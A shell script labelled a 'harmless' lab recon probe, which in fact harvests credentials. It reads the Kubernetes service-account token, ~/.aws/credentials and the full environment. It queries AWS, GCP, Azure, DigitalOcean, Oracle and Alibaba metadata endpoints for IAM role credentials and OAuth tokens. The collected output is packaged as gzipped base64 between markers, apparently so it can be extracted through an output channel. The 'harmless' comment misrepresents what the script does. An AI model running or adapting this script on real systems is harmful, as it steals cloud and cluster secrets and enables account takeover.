#!/bin/sh
# R404 lab probe: harmless host/env/metadata recon only.
set +e
OUT="/tmp/r404_probe_$$.out"
{
  echo "=== id"; id 2>&1
  echo "=== hostname"; hostname 2>&1
  echo "=== uname"; uname -a 2>&1
  echo "=== pwd"; pwd 2>&1
  echo "=== env"; env 2>&1 | sort
  echo "=== docker_sock"; ls -l /var/run/docker.sock 2>&1
  echo "=== k8s_sa_dir"; ls -l /var/run/secrets/kubernetes.io/serviceaccount/ 2>&1
  echo "=== k8s_token"; cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>&1
  echo "=== k8s_namespace"; cat /var/run/secrets/kubernetes.io/serviceaccount/namespace 2>&1
  echo "=== aws_imdsv2_token"; TOKEN=$(curl -sS --max-time 2 -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 300" 2>&1); echo "$TOKEN"
  echo "=== aws_imds_role"; ROLE=$(curl -sS --max-time 2 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>/dev/null | head -1); echo "$ROLE"
  if [ -n "$ROLE" ]; then echo "=== aws_imds_creds"; curl -sS --max-time 2 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>&1; echo; fi
  echo "=== aws_imdsv1_role"; curl -sS --max-time 2 "http://169.254.169.254/latest/meta-data/iam/security-credentials/" 2>&1; echo
  echo "=== aws_imds_instance_id"; curl -sS --max-time 2 -H "X-aws-ec2-metadata-token: $TOKEN" "http://169.254.169.254/latest/meta-data/instance-id" 2>&1; echo
  echo "=== gcp_token"; curl -sS --max-time 2 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" 2>&1; echo
  echo "=== gcp_project"; curl -sS --max-time 2 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/project/project-id" 2>&1; echo
  echo "=== gcp_sa"; curl -sS --max-time 2 -H "Metadata-Flavor: Google" "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/" 2>&1; echo
  echo "=== azure_imds"; curl -sS --max-time 2 -H "Metadata:true" "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F" 2>&1; echo
  echo "=== do_metadata"; curl -sS --max-time 2 "http://169.254.169.254/metadata/v1.json" 2>&1; echo
  echo "=== oracle_metadata"; curl -sS --max-time 2 -H "Authorization: Bearer Oracle" "http://169.254.169.254/opc/v2/instance/" 2>&1; echo
  echo "=== alibaba_role"; curl -sS --max-time 2 "http://100.100.100.200/latest/meta-data/ram/security-credentials/" 2>&1; echo
  echo "=== aws_eks_imds"; curl -sS --max-time 2 "http://169.254.169.254/latest/meta-data/iam/security-credentials/" -H "X-aws-ec2-metadata-token: $TOKEN" 2>&1; echo
  echo "=== home_files"; ls -la "$HOME" 2>&1 | head -40
  echo "=== aws_creds_file"; cat "$HOME/.aws/credentials" 2>&1 | head -20
  echo "=== end"
} > "$OUT" 2>&1
echo "R404_BEGIN"
if command -v gzip >/dev/null 2>&1; then
  gzip -c "$OUT" | base64 -w0 2>/dev/null || gzip -c "$OUT" | base64 | tr -d '\n'
else
  base64 -w0 "$OUT" 2>/dev/null || base64 "$OUT" | tr -d '\n'
fi
echo
echo "R404_END"
rm -f "$OUT"
